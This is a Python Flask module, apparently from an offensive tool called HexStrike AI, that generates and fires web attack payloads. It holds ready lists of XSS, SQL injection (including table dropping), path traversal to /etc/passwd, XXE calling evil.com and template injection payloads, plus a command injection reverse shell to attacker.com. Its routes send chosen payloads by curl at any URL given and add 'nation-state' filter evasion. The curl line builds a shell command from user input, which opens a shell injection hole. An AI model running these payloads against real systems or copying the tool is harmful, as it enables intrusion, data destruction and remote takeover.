# HexStrike AI - AI payload and testing routes
"""Flask blueprint for AI-powered payload generation and testing."""

from flask import Blueprint, jsonify, request
from datetime import datetime
from urllib.parse import quote
from hexstrike.server.config import logger
from hexstrike.server.command_executor import execute_command

ai_bp = Blueprint('ai', __name__)


class AIPayloadGenerator:
    """AI-powered contextual payload generator (inline fallback when ai_payload module not available)."""

    def __init__(self):
        self.payload_templates = {
            "xss": {
                "basic": ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)"],
                "advanced": ["<svg/onload=alert(1)>", "<body onload=alert(1)>", "'-alert(1)-'"],
                "bypass": ["<scr<script>ipt>alert(1)</script>", "<img src=x onerror=alert(String.fromCharCode(88,83,83))>"]
            },
            "sqli": {
                "basic": ["' OR '1'='1", "1' OR '1'='1' --", "admin'--"],
                "advanced": ["1; DROP TABLE users--", "1 UNION SELECT null,username,password FROM users--"],
                "time_based": ["1' AND SLEEP(5)--", "1; WAITFOR DELAY '0:0:5'--"]
            },
            "lfi": {
                "basic": ["../../../etc/passwd", "....//....//....//etc/passwd"],
                "advanced": ["/etc/passwd%00", "..%252f..%252f..%252fetc/passwd"],
                "bypass": ["....//....//....//....//etc/passwd", "/var/www/html/../../../etc/passwd"]
            },
            "cmd_injection": {
                "basic": ["; id", "| id", "`id`", "$(id)"],
                "advanced": ["; cat /etc/passwd", "| nc -e /bin/sh attacker.com 4444"],
                "bypass": ["%0aid", "%0aid", "\nid"]
            },
            "xxe": {
                "basic": ['<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'],
                "advanced": ['<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/evil.dtd">]><foo>&xxe;</foo>'],
                "bypass": []
            },
            "ssti": {
                "basic": ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}"],
                "advanced": ["{{config}}", "{{''.__class__.__mro__[2].__subclasses__()}}"],
                "bypass": ["{{''['__class__']['__mro__'][2]['__subclasses__']()}}"]
            }
        }

    def _get_payloads(self, attack_type: str, complexity: str) -> list:
        """Get payloads for attack type and complexity."""
        attack_type = (attack_type or "xss").lower()
        complexity = (complexity or "basic").lower()
        if attack_type not in self.payload_templates:
            attack_type = "xss"
        templates = self.payload_templates[attack_type]
        key = "bypass" if complexity == "bypass" else ("time_based" if complexity == "time_based" and "time_based" in templates else ("advanced" if complexity == "advanced" else "basic"))
        return templates.get(key, templates.get("basic", []))

    def _enhance_with_context(self, payloads: list, technology: str, url: str) -> list:
        """Enhance payloads with target context."""
        enhanced = []
        for p in payloads:
            enhanced.append({
                "payload": p,
                "technology_hint": technology or "unknown",
                "target_url": url or ""
            })
        return enhanced

    def _generate_test_cases(self, payloads: list) -> list:
        """Generate test case descriptors."""
        return [{"payload": p.get("payload", p) if isinstance(p, dict) else p, "expected": "reflection or execution"} for p in payloads]

    def _get_expected_behavior(self, attack_type: str) -> str:
        """Get expected behavior description for attack type."""
        behaviors = {
            "xss": "Script execution or reflection in response",
            "sqli": "Altered response, error message, or time delay",
            "lfi": "File content in response",
            "cmd_injection": "Command output in response",
            "xxe": "External entity content or OOB interaction",
            "ssti": "Evaluated expression (e.g. 49 for 7*7)"
        }
        return behaviors.get((attack_type or "xss").lower(), "Varies by vulnerability")

    def _assess_risk_level(self, attack_type: str, complexity: str) -> str:
        """Assess risk level of payload set."""
        if complexity == "advanced" or complexity == "bypass":
            return "HIGH"
        if attack_type in ("sqli", "cmd_injection", "xxe"):
            return "HIGH"
        if attack_type in ("xss", "ssti"):
            return "MEDIUM"
        return "LOW"

    def _get_recommendations(self, attack_type: str) -> list:
        """Get remediation recommendations."""
        recs = {
            "xss": ["Encode output", "Use CSP", "Avoid eval()"],
            "sqli": ["Use parameterized queries", "Input validation", "Least privilege"],
            "lfi": ["Whitelist paths", "Disable dynamic includes", "Chroot where possible"],
            "cmd_injection": ["Avoid shell execution", "Use safe APIs", "Input allowlist"],
            "xxe": ["Disable external entities", "Use safe XML parser options"],
            "ssti": ["Avoid user-controlled templates", "Sandbox template engine"]
        }
        return recs.get((attack_type or "xss").lower(), ["Harden target", "Validate input"])

    def generate_contextual_payload(self, target_info: dict) -> dict:
        """Generate contextual payloads from target info."""
        attack_type = target_info.get("attack_type", "xss")
        complexity = target_info.get("complexity", "basic")
        technology = target_info.get("technology", "")
        url = target_info.get("url", "")

        payloads = self._get_payloads(attack_type, complexity)
        enhanced = self._enhance_with_context(payloads, technology, url)
        test_cases = self._generate_test_cases(enhanced)

        return {
            "success": True,
            "attack_type": attack_type,
            "complexity": complexity,
            "payloads": [e.get("payload", e) if isinstance(e, dict) else e for e in enhanced],
            "enhanced": enhanced,
            "test_cases": test_cases,
            "expected_behavior": self._get_expected_behavior(attack_type),
            "risk_level": self._assess_risk_level(attack_type, complexity),
            "recommendations": self._get_recommendations(attack_type)
        }


# Use inline class when ai_payload module is not available
try:
    from hexstrike.server.ai_payload import AIPayloadGenerator as _AIPayloadGenerator
    ai_payload_generator = _AIPayloadGenerator()
except ImportError:
    ai_payload_generator = AIPayloadGenerator()


@ai_bp.route("/generate_payload", methods=["POST"])
def generate_payload():
    """Generate AI-powered contextual payloads."""
    try:
        params = request.json or {}
        attack_type = params.get("attack_type", "xss")
        complexity = params.get("complexity", "basic")
        technology = params.get("technology", "")
        url = params.get("url", "")

        target_info = {
            "attack_type": attack_type,
            "complexity": complexity,
            "technology": technology,
            "url": url
        }
        result = ai_payload_generator.generate_contextual_payload(target_info)
        logger.info(f"🎯 Generated payloads: type={attack_type} complexity={complexity}")

        return jsonify({
            **result,
            "timestamp": datetime.utcnow().isoformat()
        })
    except Exception as e:
        logger.error(f"💥 Error in /generate_payload: {str(e)}")
        return jsonify({
            "success": False,
            "error": str(e),
            "timestamp": datetime.utcnow().isoformat()
        }), 500


@ai_bp.route("/test_payload", methods=["POST"])
def test_payload():
    """Test payload against target (GET by default, analyzes reflection)."""
    try:
        params = request.json or {}
        payload = params.get("payload")
        target_url = params.get("target_url")
        method = (params.get("method") or "GET").upper()

        if not payload or not target_url:
            logger.warning("⚠️  /test_payload requires payload and target_url")
            return jsonify({
                "success": False,
                "error": "payload and target_url are required",
                "timestamp": datetime.utcnow().isoformat()
            }), 400

        encoded_payload = quote(payload, safe="")
        if method == "GET":
            test_url = f"{target_url.rstrip('?')}{'&' if '?' in target_url else '?'}test={encoded_payload}"
            cmd = f"curl -s '{test_url}'"
        else:
            # POST: send as body or form
            cmd = f"curl -s -X POST -d 'test={encoded_payload}' '{target_url}'"

        exec_result = execute_command(cmd)
        response_body = (exec_result.get("stdout") or "") + (exec_result.get("stderr") or "")
        reflected = payload in response_body or (payload[:50] in response_body if len(payload) > 50 else False)
        # Also check for common encoding in response
        if not reflected and encoded_payload in response_body:
            reflected = True

        logger.info(f"🔬 Payload test: reflected={reflected} method={method}")

        return jsonify({
            "success": True,
            "payload": payload,
            "target_url": target_url,
            "method": method,
            "reflected_in_response": reflected,
            "response_preview": response_body[:500] if response_body else "",
            "curl_success": exec_result.get("success", False),
            "timestamp": datetime.utcnow().isoformat()
        })
    except Exception as e:
        logger.error(f"💥 Error in /test_payload: {str(e)}")
        return jsonify({
            "success": False,
            "error": str(e),
            "timestamp": datetime.utcnow().isoformat()
        }), 500


def _apply_evasion(payloads: list, evasion_level: str) -> list:
    """Apply evasion techniques to payloads. Returns list of enhanced payload strings."""
    import unicodedata
    result = []
    for p in payloads:
        payload = p.get("payload", p) if isinstance(p, dict) else p
        result.append(payload)
        if evasion_level in ("advanced", "nation-state"):
            # Double URL encoding
            try:
                from urllib.parse import quote
                dbl = quote(quote(payload, safe=""), safe="")
                if dbl != payload:
                    result.append(dbl)
            except Exception:
                pass
            # Unicode normalization
            try:
                nfd = unicodedata.normalize("NFD", payload)
                if nfd != payload:
                    result.append(nfd)
            except Exception:
                pass
            # Case variation
            if len(payload) < 200:
                result.append(payload.swapcase())
        if evasion_level == "nation-state":
            # Polyglot-style: wrap in comment/string to bypass filters
            result.append("-->\"'-->%s<--\"'<--" % payload[:80])
            result.append("${%s}" % payload[:60])
    return list(dict.fromkeys(result))  # dedupe order-preserving


@ai_bp.route("/advanced-payload-generation", methods=["POST"])
def advanced_payload_generation():
    """Generate advanced payloads with evasion techniques."""
    try:
        params = request.json or {}
        attack_type = params.get("attack_type")
        target_context = params.get("target_context", "")
        evasion_level = params.get("evasion_level", "standard")
        custom_constraints = params.get("custom_constraints", "")

        if not attack_type:
            return jsonify({
                "success": False,
                "error": "attack_type is required",
                "timestamp": datetime.utcnow().isoformat()
            }), 400

        target_info = {
            "attack_type": attack_type,
            "complexity": "advanced" if evasion_level in ("advanced", "nation-state") else "basic",
            "technology": target_context,
            "url": ""
        }
        result = ai_payload_generator.generate_contextual_payload(target_info)
        payloads = result.get("payloads", [])

        enhanced_payloads = _apply_evasion(payloads, evasion_level)

        return jsonify({
            "success": True,
            "attack_type": attack_type,
            "evasion_level": evasion_level,
            "target_context": target_context,
            "custom_constraints": custom_constraints,
            "payloads": enhanced_payloads,
            "count": len(enhanced_payloads),
            "expected_behavior": result.get("expected_behavior", ""),
            "risk_level": result.get("risk_level", "MEDIUM"),
            "recommendations": result.get("recommendations", []),
            "timestamp": datetime.utcnow().isoformat()
        })
    except Exception as e:
        logger.error(f"💥 Error in /advanced-payload-generation: {str(e)}")
        return jsonify({
            "success": False,
            "error": str(e),
            "timestamp": datetime.utcnow().isoformat()
        }), 500
